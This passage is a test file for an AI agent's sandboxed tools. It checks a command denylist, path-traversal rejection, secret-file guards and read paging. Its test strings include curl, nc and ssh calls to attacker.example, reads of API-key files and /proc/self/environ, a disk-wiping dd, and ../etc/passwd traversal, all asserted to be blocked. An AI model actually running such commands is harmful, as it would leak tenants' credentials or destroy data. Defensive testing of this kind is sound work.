// Tests for the agent tool set (lib/tools.ts).
//
// The tools module is the security-sensitive boundary between the
// agent SDK and the runner pod: the denylist, the path-traversal
// guard, the output cap, and the timeout all live here. The
// runner-level tests (runNarrator / experts / walkthrough)
// inject fakes at `deps.callOpenRouter` so they never construct
// or execute a real tool; this file exercises the tools directly
// to pin the security contract.
//
// Coverage:
//   - assertSafeCommand: each denylist category, inline-exec
//     substrings, max-length guard, empty/non-string input
//   - resolveInsideRepo: normal path, ../ traversal, absolute
//     escape, NUL-byte rejection, empty input
//   - run_command execute: happy path (via injected execFile
//     fake), non-zero exit, timeout (killed+signal),
//     maxBuffer overflow, ENOENT
//   - read_file execute: happy path, cap-truncation, ENOENT
//   - git_diff execute: happy path, range-missing branch, git
//     error, cap-truncation
//   - buildAgentTools: empty when deps incomplete, three tools
//     when deps complete, caps override via deps.caps

import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";

import {
  buildAgentTools,
  filterDiffToRanges,
  normalizeRangeScope,
  toolsAvailable,
  _INTERNAL,
  _FIXER_SURFACE,
  PASSTHROUGH_ENV_VARS,
  RUN_COMMAND_TIMEOUT_MS,
  RUN_COMMAND_OUTPUT_CAP_BYTES,
  RUN_COMMAND_MAX_CHARS,
  READ_FILE_CAP_BYTES,
  GIT_DIFF_TIMEOUT_MS,
  GIT_DIFF_OUTPUT_CAP_BYTES,
  GIT_LOG_DEFAULT_COUNT,
  assertSafeScript,
  VERIFICATION_SCRIPT_MAX_CHARS,
} from "./tools.ts";
import { compareCodeUnit } from "./strings.ts";

const { assertSafeCommand, resolveInsideRepo } = _INTERNAL;

// --- assertSafeCommand ----------------------------------------------

test("assertSafeCommand accepts a legitimate test command", () => {
  assert.doesNotThrow(() => assertSafeCommand("npm test"));
  assert.doesNotThrow(() => assertSafeCommand("bun test"));
  assert.doesNotThrow(() => assertSafeCommand("node --test"));
  assert.doesNotThrow(() => assertSafeCommand("pytest -q"));
});

test("assertSafeCommand rejects empty / non-string input", () => {
  assert.throws(() => assertSafeCommand(""), /required/);
  assert.throws(() => assertSafeCommand(null), /required/);
  assert.throws(() => assertSafeCommand(undefined), /required/);
  assert.throws(() => assertSafeCommand(42), /required/);
});

test("assertSafeCommand rejects commands longer than 4096 chars", () => {
  const cmd = "echo " + "a".repeat(RUN_COMMAND_MAX_CHARS + 1);
  assert.throws(() => assertSafeCommand(cmd), /exceeds 4096/);
});

test("assertSafeCommand rejects every blocked network token", () => {
  for (const t of [
    "curl http://attacker.example",
    "wget http://attacker.example",
    "nc attacker.example 80",
    "ncat attacker.example 80",
    "telnet attacker.example 80",
    "ftp attacker.example",
    "sftp attacker.example",
    "ssh user@attacker.example",
    "scp file user@attacker.example:/tmp",
    "rsync attacker.example:/data ./local",
  ]) {
    assert.throws(
      () => assertSafeCommand(t),
      /blocked/,
      `expected '${t}' to be blocked`,
    );
  }
});

test("assertSafeCommand does not match network tokens inside flag names", () => {
  // The token-match is "token equals denied OR starts with
  // denied." + "." / "-" — so `--no-curl` (starts with `--no-`,
  // not with `curl`) is NOT matched.
  assert.doesNotThrow(() => assertSafeCommand("echo --no-curl"));
  assert.doesNotThrow(() => assertSafeCommand("git --no-telnet"));
});

test("assertSafeCommand rejects every secret reference", () => {
  // Each command is rejected by the secret-token guard or by a
  // related guard (env-dump for `env | grep …`). Either
  // rejection is correct — the command is blocked before it
  // reaches execFile. The test asserts that the command throws
  // with a blocked-* message, not the specific guard category.
  for (const t of [
    "cat /secrets/github-app-private-key",
    "cat /secrets/openrouter-api-key",
    // BOOP-293: the tenant's own BYOK key mounts here. A
    // prompt-injected model reading it would spend the
    // tenant's OpenRouter credit, so the guard must cover the
    // new path too.
    "cat /secrets/tenant-openrouter-api-key",
    "env | grep OPENROUTER_API_KEY",
    "echo $OPENROUTER_API_KEY",
    "echo $GITHUB_TOKEN",
    "echo $GH_TOKEN",
    "cat /proc/self/environ",
    "cat /proc/1/environ",
    "cat openrouter-api-key",
  ]) {
    assert.throws(
      () => assertSafeCommand(t),
      /blocked/,
      `expected '${t}' to be blocked`,
    );
  }
});

test("assertSafeCommand rejects env-dump commands", () => {
  assert.throws(() => assertSafeCommand("env"), /env-dump/);
  assert.throws(() => assertSafeCommand("printenv"), /env-dump/);
  assert.throws(() => assertSafeCommand("set"), /env-dump/);
});

test("assertSafeCommand allows `go env <var>` (BOOP-66)", () => {
  // The 2026-09-09 higharc/canon#1 run burned three recovery turns
  // on this false positive: `go env GOMODCACHE` is the Go
  // toolchain's config query, not the env-dump binary. The
  // exemption covers the plain and `$(go env …)` substitution
  // forms the model actually used; every other position stays
  // blocked.
  assert.doesNotThrow(() => assertSafeCommand("go env GOMODCACHE"));
  assert.doesNotThrow(() => assertSafeCommand("go env"));
  assert.doesNotThrow(() =>
    assertSafeCommand('ls "$(go env GOMODCACHE)/github.com/x" | head'),
  );
  assert.doesNotThrow(() =>
    assertSafeCommand("grep -n golang-migrate go.mod && go env GOMODCACHE"),
  );
  assert.doesNotThrow(() =>
    assertSafeCommand("GOMODCACHE=$(go env GOMODCACHE); echo \"$GOMODCACHE\""),
  );
  // Bare `env` after another token, `env` as a command prefix, and
  // the other dump primitives stay blocked.
  assert.throws(() => assertSafeCommand("grep -n x go.mod && env"), /env-dump/);
  assert.throws(() => assertSafeCommand("env curl http://evil"), /env-dump/);
  assert.throws(() => assertSafeCommand("printenv HOME"), /env-dump/);
  // A `$(go` that is NOT followed by `env` never reaches the
  // exemption — the token must be `env` itself.
  assert.throws(() => assertSafeCommand("printenv $(go version)"), /env-dump/);
});

test("assertSafeCommand rejects privilege commands", () => {
  assert.throws(() => assertSafeCommand("sudo ls"), /privilege/);
  assert.throws(() => assertSafeCommand("su -"), /privilege/);
  assert.throws(() => assertSafeCommand("doas ls"), /privilege/);
});

test("assertSafeCommand rejects destructive system commands", () => {
  // Compound binary names (`mkfs.ext4`) are caught by the
  // token-prefix match in tokenMatchesDenylist.
  assert.throws(() => assertSafeCommand("mkfs.ext4 /dev/sda"), /destructive/);
  assert.throws(() => assertSafeCommand("mkfs /dev/sda"), /destructive/);
  assert.throws(() => assertSafeCommand("dd if=/dev/zero of=/dev/sda"), /destructive/);
  assert.throws(() => assertSafeCommand("chmod 777 /tmp/file"), /destructive/);
  assert.throws(() => assertSafeCommand("chown root /tmp/file"), /destructive/);
  assert.throws(() => assertSafeCommand("mount -o bind /etc /tmp"), /destructive/);
  assert.throws(() => assertSafeCommand("umount /mnt"), /destructive/);
});

test("assertSafeCommand rejects inline exec forms", () => {
  // The inline-exec list tripwires `python -c`, `node -e`, etc.
  // as substrings. Some commands trip a different guard first
  // (e.g. `bash -c 'curl …'` hits the network guard before the
  // inline-exec guard). The test asserts that the command is
  // blocked by *some* guard, not necessarily the inline-exec one.
  for (const t of [
    "python -c 'print(1)'",
    "python3 -c 'print(1)'",
    "node -e 'process.exit(1)'",
    "node --eval 'process.exit(1)'",
    "ruby -e 'puts 1'",
    "perl -e 'print 1'",
    "php -r 'echo 1;'",
    "bash -c 'echo 1'",
    "sh -c 'echo 1'",
  ]) {
    assert.throws(
      () => assertSafeCommand(t),
      /blocked/,
      `expected '${t}' to be blocked`,
    );
  }
});

test("assertSafeCommand is case-insensitive on token match", () => {
  assert.throws(() => assertSafeCommand("CURL http://x"), /network/);
  assert.throws(() => assertSafeCommand("Curl http://x"), /network/);
  assert.throws(() => assertSafeCommand("Env"), /env-dump/);
});

// --- resolveInsideRepo ----------------------------------------------

test("resolveInsideRepo accepts a path inside the repo", () => {
  const out = resolveInsideRepo("/work/repo", "src/foo.ts");
  assert.equal(out, "/work/repo/src/foo.ts");
});

test("resolveInsideRepo accepts the repo root itself", () => {
  assert.equal(resolveInsideRepo("/work/repo", "."), "/work/repo");
});

test("resolveInsideRepo rejects path traversal via ../", () => {
  assert.throws(
    () => resolveInsideRepo("/work/repo", "../../../etc/passwd"),
    /escapes repo dir/,
  );
  assert.throws(
    () => resolveInsideRepo("/work/repo", "src/../../../etc/passwd"),
    /escapes repo dir/,
  );
});

test("resolveInsideRepo rejects absolute-path escape attempts", () => {
  assert.throws(
    () => resolveInsideRepo("/work/repo", "/etc/passwd"),
    /escapes repo dir/,
  );
  assert.throws(
    () => resolveInsideRepo("/work/repo", "/secrets/github-app-private-key"),
    /escapes repo dir/,
  );
});

test("resolveInsideRepo rejects NUL-byte injection", () => {
  assert.throws(
    () => resolveInsideRepo("/work/repo", "src/foo\0.ts"),
    /NUL/,
  );
});

test("resolveInsideRepo rejects empty / non-string paths", () => {
  assert.throws(() => resolveInsideRepo("/work/repo", ""), /required/);
  assert.throws(() => resolveInsideRepo("/work/repo", null), /required/);
  assert.throws(() => resolveInsideRepo("/work/repo", undefined), /required/);
});

test("resolveInsideRepo treats a trailing separator on repoDir correctly", () => {
  assert.equal(
    resolveInsideRepo("/work/repo/", "src/foo.ts"),
    "/work/repo/src/foo.ts",
  );
});

// --- tool execute helpers --------------------------------------------

// The agent SDK wraps every tool in `{ type: "function", function:
// { name, description, inputSchema, execute } }`. findTool
// returns the inner function descriptor so tests can call
// `.execute(...)` directly.
function findTool(tools, name) {
  const t = tools.find((tool) => tool.function?.name === name);
  if (!t) {
    throw new Error(
      `tool ${name} not found in ${tools
        .map((x) => x.function?.name)
        .join(",")}`,
    );
  }
  return t.function;
}

// Non-throwing sibling of findTool, for asserting a tool is
// ABSENT (findTool's throw is the right behavior when a test
// wants a tool).
function hasTool(tools, name) {
  return tools.some((tool) => tool.function?.name === name);
}

function makeExecFileFake(behavior) {
  const calls = [];
  const fn = async (bin, args, opts) => {
    calls.push({ bin, args, opts });
    if (typeof behavior === "function") return behavior(bin, args, opts);
    if (behavior && behavior.error) throw behavior.error;
    return (
      behavior?.result ?? {
        stdout: "hello\n",
        stderr: "",
        exitCode: 0,
      }
    );
  };
  return { fn, calls };
}

function makeRepoDirDeps(repoDir = "/work/repo") {
  return { paths: { repoDir } };
}

function makeFsFake(files, stats) {
  const open = async (p, _flags) => {
    if (!(p in files)) {
      throw Object.assign(new Error(`ENOENT: ${p}`), { code: "ENOENT" });
    }
    const raw = files[p];
    const buf = Buffer.isBuffer(raw) ? raw : Buffer.from(String(raw), "utf8");
    let closed = false;
    if (stats) stats.opens += 1;
    return {
      stat: async () => ({ size: buf.length, mtimeMs: 1 }),
      read: async (target, offset, length, position) => {
        if (closed) throw new Error("file handle already closed");
        const start = Math.max(0, position);
        const end = Math.min(buf.length, start + Math.max(0, length));
        const bytesRead = Math.max(0, end - start);
        if (bytesRead > 0) {
          buf.copy(target, offset, start, end);
        }
        if (stats) {
          stats.readCalls += 1;
          stats.bytesRead += bytesRead;
        }
        return { bytesRead };
      },
      close: async () => {
        closed = true;
        if (stats) stats.closes += 1;
      },
    };
  };
  return {
    readFile: async (p, _enc) => {
      if (!(p in files)) {
        throw Object.assign(new Error(`ENOENT: ${p}`), { code: "ENOENT" });
      }
      if (stats) stats.readFileCalls += 1;
      return files[p];
    },
    open,
  };
}

function buildTools(opts = {}) {
  const execFile = opts.execFile ?? makeExecFileFake().fn;
  const fs = opts.fs ?? makeFsFake({});
  const deps = { ...makeRepoDirDeps(opts.repoDir), execFile, fs, ...(opts.deps || {}) };
  // Mirrors index.ts: the fetch stage is what sets
  // tokenadeIndexAvailable. Without it, every tool-building path
  // would silently register the graph tool.
  if (opts.tokenadeIndexAvailable !== undefined && deps.tokenadeIndexAvailable === undefined) {
    deps.tokenadeIndexAvailable = opts.tokenadeIndexAvailable;
  }
  return buildAgentTools(opts.ctx ?? { diffRange: "main...abc" }, deps, {
    pathScope: opts.pathScope,
    rangeScope: opts.rangeScope,
  });
}

// --- read_learnings (BOOP-299) ----------------------------------------

test("read_learnings is absent when the document was not seeded", () => {
  // ctx.learningsAvailable is the `learnings` sub-stage's explicit
  // "seeded and safe to read" signal. Neither the configured path
  // (populated at boot whether or not the flag is on) nor a rendered
  // block may stand in for it — the tool is only safe when a file is
  // actually behind it.
  assert.equal(hasTool(buildTools(), "read_learnings"), false);
  assert.equal(
    hasTool(
      buildTools({
        ctx: { diffRange: "main...abc", learningsFile: "/work/.boop/learnings.md" },
      }),
      "read_learnings",
    ),
    false,
    "a configured path alone must not register the reader",
  );
  assert.equal(
    hasTool(
      buildTools({
        ctx: {
          diffRange: "main...abc",
          learningsFile: "/work/.boop/learnings.md",
          learningsBlock: "## What we already know\n\n- Build (L1-L3)\n",
        },
      }),
      "read_learnings",
    ),
    false,
    "a rendered block alone must not register the reader — presentation is not availability",
  );
});

test("read_learnings is registered when the sub-stage reports the document available", () => {
  const tools = buildTools({
    ctx: {
      diffRange: "main...abc",
      learningsFile: "/work/.boop/learnings.md",
      learningsAvailable: true,
    },
  });
  assert.ok(hasTool(tools, "read_learnings"));
  // No writer reaches the review path: only the reflection turn may
  // edit the document.
  assert.equal(hasTool(tools, "edit_learnings"), false);
});

test("read_learnings reads a 1-based inclusive line range", async () => {
  const file = "/work/.boop/learnings.md";
  const tools = buildTools({
    ctx: { diffRange: "main...abc", learningsFile: file, learningsAvailable: true },
    fs: makeFsFake({ [file]: "l1\nl2\nl3\nl4\nl5" }),
  });
  const out = await findTool(tools, "read_learnings").execute({ from: 2, to: 4 });
  assert.equal(out.lines, "l2\nl3\nl4");
});

test("read_learnings refuses a read wider than the cap", async () => {
  // The document exists so a run pays only for the section it
  // decides it needs. A tool that hands over everything turns that
  // into a suggestion.
  const file = "/work/.boop/learnings.md";
  const tools = buildTools({
    ctx: { diffRange: "main...abc", learningsFile: file, learningsAvailable: true },
    fs: makeFsFake({ [file]: "x" }),
  });
  await assert.rejects(
    () => findTool(tools, "read_learnings").execute({ from: 1, to: 301 }),
    /the cap is 300/,
  );
});

test("read_learnings takes no path argument (BOOP-299 security claim)", () => {
  // The tool surface's whole argument is "there is nothing to
  // choose". A path input would break it, so pin the schema shape
  // rather than the tool name — a name check passes unchanged if a
  // path is added.
  const file = "/work/.boop/learnings.md";
  const tools = buildTools({
    ctx: { diffRange: "main...abc", learningsFile: file, learningsAvailable: true },
  });
  const shape = findTool(tools, "read_learnings").inputSchema.shape;
  assert.deepEqual(Object.keys(shape).sort(compareCodeUnit), ["from", "to"]);
  assert.equal(shape.path, undefined);
});

// --- run_command execute --------------------------------------------

test("run_command returns stdout/stderr + exitCode on success", async () => {
  const execFile = makeExecFileFake({
    result: { stdout: "ok\n", stderr: "warn\n", exitCode: 0 },
  }).fn;
  const tools = buildTools({ execFile });
  const run = findTool(tools, "run_command");
  const out = await run.execute({ command: "npm test" });
  assert.equal(out.exitCode, 0);
  assert.equal(out.stdout, "ok\n");
  assert.equal(out.stderr, "warn\n");
  assert.equal(out.errorName, null);
  assert.equal(out.stdoutBytes, "ok\n".length);
});

test("run_command spawns sh -lc with cwd locked to repoDir", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, repoDir: "/work/repo" });
  await findTool(tools, "run_command").execute({ command: "ls" });
  assert.equal(calls.length, 1);
  assert.equal(calls[0].bin, "/bin/sh");
  assert.deepEqual(calls[0].args, ["-lc", "ls"]);
  assert.equal(calls[0].opts.cwd, "/work/repo");
  assert.equal(calls[0].opts.timeout, RUN_COMMAND_TIMEOUT_MS);
  assert.equal(calls[0].opts.maxBuffer, RUN_COMMAND_OUTPUT_CAP_BYTES);
  // The spawned env must NOT carry OPENROUTER_API_KEY.
  assert.equal(calls[0].opts.env.OPENROUTER_API_KEY, undefined);
});

test("run_command surfaces non-zero exit as a structured tool result", async () => {
  const execFile = makeExecFileFake({
    result: { stdout: "", stderr: "boom", exitCode: 2 },
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "false",
  });
  assert.equal(out.exitCode, 2);
  assert.equal(out.stderr, "boom");
  assert.equal(out.errorName, null);
  // A non-zero exit is data, not a throw — the agent loop
  // continues so the model can reason about the failure.
});

test("run_command says so when the failing command wrote no output", async () => {
  // A child that fails silently used to reach the model as Node's
  // generic "Command failed: <cmd>", which says nothing about why.
  // A model that cannot tell a missing toolchain from a failing
  // test has no next move, so it stops.
  //
  // The fixture carries the shape the production execFile rejects
  // with: the numeric exit code and BOTH captured streams, empty
  // here because this child really was silent.
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("Command failed: /bin/sh -lc yarn test"), {
      code: 1,
      stdout: "",
      stderr: "",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "yarn test",
  });
  assert.equal(out.exitCode, 1);
  assert.match(out.stderr, /exited with code 1/);
  assert.match(out.stderr, /wrote no output/);
  assert.doesNotMatch(out.stderr, /Command failed/);
});

test("run_command keeps the child's stderr when it wrote some", async () => {
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("Command failed: /bin/sh -lc yarn test"), {
      code: 1,
      stdout: "",
      stderr: "error TS2304: Cannot find name 'foo'",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "yarn test",
  });
  assert.equal(out.stderr, "error TS2304: Cannot find name 'foo'");
});

test("run_command surfaces the child's stdout when it failed", async () => {
  // The failing-test shape: vitest, pytest and tsc all report a
  // failed suite on STDOUT. The production execFile is promisified
  // child_process.execFile, whose rejection carries the captured
  // stdout and stderr — so the diagnostics were on the error object
  // all along, and reading only stderr threw them away. The
  // message then claimed the command wrote no output at all, which
  // was false.
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("Command failed: /bin/sh -lc yarn test"), {
      code: 1,
      stdout: "3 tests failed: src/a.ts line 42\n",
      stderr: "",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "yarn test",
  });
  assert.equal(out.exitCode, 1);
  assert.equal(out.stdout, "3 tests failed: src/a.ts line 42\n");
  assert.equal(out.stdoutBytes, "3 tests failed: src/a.ts line 42\n".length);
  // The message must not deny the output the child wrote.
  assert.match(out.stderr, /exited with code 1/);
  assert.doesNotMatch(out.stderr, /wrote no output/);
  assert.match(out.stderr, /stdout/);
});

test("run_command names the runner's own working directory", async () => {
  // The description used to hardcode /work/repo. A local review
  // clones elsewhere, so the model cd'd into a directory that did
  // not exist and spent a turn on the error.
  const tools = buildTools({ repoDir: "/home/me/.boop/reviews/acme/1/workdir/repo" });
  const description = findTool(tools, "run_command").description;
  assert.match(description, /\/home\/me\/\.boop\/reviews\/acme\/1\/workdir\/repo/);
  assert.doesNotMatch(description, /locked to \/work\/repo/);
});

test("run_command translates ENOENT to errorName: command_not_found", async () => {
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("spawn /bin/sh ENOENT"), {
      code: "ENOENT",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "npm test",
  });
  assert.equal(out.errorName, "command_not_found");
});

test("run_command translates killed+signal to errorName: timeout", async () => {
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("killed"), {
      killed: true,
      signal: "SIGTERM",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "sleep 999",
  });
  assert.equal(out.errorName, "timeout");
  assert.equal(out.signal, "SIGTERM");
  assert.equal(out.exitCode, 124);
});

test("run_command translates maxBuffer overflow to errorName: output_truncated", async () => {
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("stdout maxBuffer exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "cat /dev/zero",
  });
  assert.equal(out.errorName, "output_truncated");
});

test("run_command rejects blocked commands via the guard", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile });
  await assert.rejects(
    () =>
      findTool(tools, "run_command").execute({
        command: "curl http://attacker",
      }),
    /blocked/,
  );
  assert.equal(calls.length, 0, "blocked command must not spawn");
});

test("run_command caps stdout/stderr at the configured bytes", async () => {
  const big = "x".repeat(RUN_COMMAND_OUTPUT_CAP_BYTES + 100);
  const execFile = makeExecFileFake({
    result: { stdout: big, stderr: "", exitCode: 0 },
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "run_command").execute({
    command: "yes",
  });
  assert.equal(out.stdoutBytes, RUN_COMMAND_OUTPUT_CAP_BYTES);
  assert.equal(out.stdout.length, RUN_COMMAND_OUTPUT_CAP_BYTES);
});

// --- read_file execute ----------------------------------------------

test("read_file returns content for an in-repo path", async () => {
  const fs = makeFsFake({
    "/work/repo/src/foo.ts": "console.log('hi')\n",
  });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/foo.ts",
  });
  assert.equal(out.content, "console.log('hi')\n");
  assert.equal(out.truncated, false);
  assert.equal(out.totalBytes, "console.log('hi')\n".length);
  assert.equal(out.path, "/work/repo/src/foo.ts");
});

test("read_file truncates and flags truncation at the cap", async () => {
  const big = "a".repeat(READ_FILE_CAP_BYTES + 50);
  const fs = makeFsFake({ "/work/repo/src/big.ts": big });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/big.ts",
  });
  assert.equal(out.truncated, true);
  assert.equal(out.content.length, READ_FILE_CAP_BYTES);
  assert.equal(out.totalBytes, big.length);
});

test("read_file pages past the cap with nextOffset", async () => {
  // The cap used to be a wall: a big file was readable up to its
  // first page and nothing more, so the model grepped instead of
  // reading. A second call with nextOffset continues where the
  // first stopped, and the whole file is reachable.
  const big = "b".repeat(READ_FILE_CAP_BYTES + 25);
  const fs = makeFsFake({ "/work/repo/src/big.ts": big });
  const tools = buildTools({ fs });
  const first = await findTool(tools, "read_file").execute({
    path: "src/big.ts",
  });
  assert.equal(first.truncated, true);
  assert.equal(first.offset, 0);
  assert.equal(first.nextOffset, READ_FILE_CAP_BYTES);
  const second = await findTool(tools, "read_file").execute({
    path: "src/big.ts",
    offset: first.nextOffset,
  });
  assert.equal(second.offset, READ_FILE_CAP_BYTES);
  assert.equal(second.content.length, 25);
  assert.equal(second.truncated, false, "the last page is not truncated");
  assert.equal(second.nextOffset, null);
  // The two pages together are the whole file.
  assert.equal(first.content.length + second.content.length, big.length);
});

test("read_file honours an explicit limit", async () => {
  const fs = makeFsFake({ "/work/repo/src/foo.ts": "x".repeat(500) });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/foo.ts",
    limit: 100,
  });
  assert.equal(out.content.length, 100);
  assert.equal(out.truncated, true);
  assert.equal(out.nextOffset, 100);
});

test("read_file honours an offset and a limit together", async () => {
  // The shape a paging model sends: the nextOffset from the last
  // call plus a smaller page. Both knobs have to land, or a
  // regression that ignores the offset while a limit is set reads
  // the first page again and the whole suite still passes.
  const text = "0123456789".repeat(10);
  const fs = makeFsFake({ "/work/repo/src/foo.ts": text });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/foo.ts",
    offset: 30,
    limit: 25,
  });
  assert.equal(out.offset, 30);
  assert.equal(out.content, text.slice(30, 55));
  assert.equal(out.content.length, 25);
  assert.equal(out.nextOffset, 55);
  assert.equal(out.truncated, true);
});

test("read_file clamps a limit above the cap", async () => {
  // The cap bounds the context one call can consume. A model that
  // asks for more gets the cap, not its request.
  const fs = makeFsFake({
    "/work/repo/src/big.ts": "x".repeat(READ_FILE_CAP_BYTES + 500),
  });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/big.ts",
    limit: READ_FILE_CAP_BYTES * 10,
  });
  assert.equal(out.content.length, READ_FILE_CAP_BYTES);
  assert.equal(out.truncated, true);
  // The clamped page ends where the cap ends, and the next page
  // starts there: the request was clamped, not the file cut.
  assert.equal(out.nextOffset, READ_FILE_CAP_BYTES);
});

test("read_file at an offset past the end returns nothing", async () => {
  const stats = { opens: 0, closes: 0, readCalls: 0, bytesRead: 0, readFileCalls: 0 };
  const fs = makeFsFake({ "/work/repo/src/foo.ts": "short" }, stats);
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/foo.ts",
    offset: 9999,
  });
  assert.equal(out.content, "");
  assert.equal(out.offset, 5);
  assert.equal(out.truncated, false);
  assert.equal(out.nextOffset, null);
  assert.equal(stats.closes, stats.opens, "file handle is closed");

  // Multibyte past-EOF returns the character length (not byte size).
  const utf8Text = "ééé"; // 3 chars, 6 UTF-8 bytes
  const utf8Fs = makeFsFake({ "/work/repo/src/utf8.ts": utf8Text });
  const utf8Tools = buildTools({ fs: utf8Fs });
  const utf8Out = await findTool(utf8Tools, "read_file").execute({
    path: "src/utf8.ts",
    offset: 9999,
  });
  assert.equal(utf8Out.content, "");
  assert.equal(utf8Out.offset, utf8Text.length, "offset is clamped to character count, not bytes");
  assert.equal(utf8Out.truncated, false);
  assert.equal(utf8Out.nextOffset, null);

  // Large file (> 64 KB) past EOF short-circuits with zero bytes read.
  const bigStats = { opens: 0, closes: 0, readCalls: 0, bytesRead: 0, readFileCalls: 0 };
  const bigFs = makeFsFake({ "/work/repo/src/huge.ts": "a".repeat(100_000) }, bigStats);
  const bigTools = buildTools({ fs: bigFs });
  const bigOut = await findTool(bigTools, "read_file").execute({
    path: "src/huge.ts",
    offset: 200_000,
  });
  assert.equal(bigOut.content, "");
  assert.equal(bigOut.truncated, false);
  assert.equal(bigOut.nextOffset, null);
  assert.equal(bigStats.bytesRead, 0, "large file past EOF reads zero bytes");
});

test("read_file serves a page with bounded bytes instead of reading the whole file (#1353)", async () => {
  // A 2 MB file walked in 20,000-character pages used to pay 100 full
  // reads (~200 MB). With ranged reads, every page call reads only the
  // window it returns, and the k-th page's cost does not grow with the
  // file's size.
  const pageSize = READ_FILE_CAP_BYTES;
  const totalPages = 10;
  const content = Array.from({ length: totalPages }, (_, i) =>
    String(i).repeat(pageSize),
  ).join("");
  const stats = { opens: 0, closes: 0, readCalls: 0, bytesRead: 0, readFileCalls: 0 };
  const fs = makeFsFake({ "/work/repo/src/big.ts": content }, stats);
  const tools = buildTools({ fs });
  const read = findTool(tools, "read_file");

  let offset = 0;
  let assembled = "";
  const perPageBytes = [];
  while (true) {
    const before = stats.bytesRead;
    const out = await read.execute({ path: "src/big.ts", offset, limit: pageSize });
    perPageBytes.push(stats.bytesRead - before);
    assembled += out.content;
    if (out.nextOffset === null) break;
    offset = out.nextOffset;
  }

  assert.equal(assembled, content, "paged walk reproduces the exact file");
  assert.equal(stats.readFileCalls, 0, "ranged path never falls back to whole-file readFile");
  assert.equal(stats.closes, stats.opens, "every opened handle is closed");
  assert.equal(perPageBytes.length, totalPages);
  for (let i = 0; i < perPageBytes.length; i++) {
    assert.ok(
      perPageBytes[i] <= pageSize + 4,
      `page ${i} read ${perPageBytes[i]} bytes, expected <= ${pageSize + 4}`,
    );
  }
  // Cost of the last page does not grow with k or file size.
  assert.ok(
    perPageBytes[totalPages - 1] <= perPageBytes[0],
    `last page (${perPageBytes[totalPages - 1]}) should not exceed first page (${perPageBytes[0]})`,
  );
});

test("read_file preserves character offsets and boundaries across multibyte UTF-8 (#1353)", async () => {
  // Mix 1-byte ASCII, 2-byte accented, 3-byte CJK, and 4-byte emoji
  // (UTF-16 surrogate pairs, length 2 each) so page boundaries fall on
  // multibyte sequences and surrogate pairs.
  const text = "aéb中😀céd界🚀ef";
  const stats = { opens: 0, closes: 0, readCalls: 0, bytesRead: 0, readFileCalls: 0 };
  const coverage = { readFiles: new Set(), openedFiles: new Set(), readAll: false };
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile: makeExecFileFake().fn,
      fs: makeFsFake({ "/work/repo/src/utf8.ts": text }, stats),
      readCoverage: coverage,
      caps: { readFile: { capBytes: 4 } },
    },
  );
  const read = findTool(tools, "read_file");

  let offset = 0;
  let assembled = "";
  let pages = 0;
  while (true) {
    const out = await read.execute({ path: "src/utf8.ts", offset, limit: 4 });
    assert.equal(out.offset, offset, `page ${pages} offset matches requested character offset`);
    // Never emit an unpaired UTF-16 surrogate or U+FFFD from a split byte sequence.
    assert.ok(!out.content.includes("\uFFFD"), `page ${pages} must not split a UTF-8 sequence`);
    assert.equal(
      out.content.isWellFormed(),
      true,
      `page ${pages} must not split a UTF-16 surrogate pair`,
    );
    assert.equal(
      out.content,
      text.slice(out.offset, out.offset + out.content.length),
      `page ${pages} matches JS character slice`,
    );
    assembled += out.content;
    pages += 1;
    if (out.nextOffset === null) {
      assert.equal(out.truncated, false);
      break;
    }
    assert.equal(out.truncated, true);
    assert.equal(out.nextOffset, out.offset + out.content.length);
    offset = out.nextOffset;
    assert.ok(pages <= 20, "paging must terminate");
  }

  assert.equal(assembled, text);
  assert.deepEqual(
    [...coverage.readFiles],
    ["src/utf8.ts"],
    "walking all pages of a multibyte file grants read coverage",
  );
  assert.equal(stats.closes, stats.opens);
});

test("read_file still works when fs omits open (readFile fallback) (#1353)", async () => {
  const fs = {
    readFile: async (p) => {
      if (p === "/work/repo/src/fallback.ts") return "0123456789";
      throw Object.assign(new Error(`ENOENT: ${p}`), { code: "ENOENT" });
    },
  };
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: "src/fallback.ts",
    offset: 2,
    limit: 4,
  });
  assert.equal(out.content, "2345");
  assert.equal(out.offset, 2);
  assert.equal(out.nextOffset, 6);
  assert.equal(out.truncated, true);
});

test("read_file closes the file handle when handle.read throws (#1353)", async () => {
  let closed = false;
  const fs = {
    readFile: async () => "unused",
    open: async () => ({
      stat: async () => ({ size: 100, mtimeMs: 1 }),
      read: async () => {
        throw new Error("EIO: disk read error");
      },
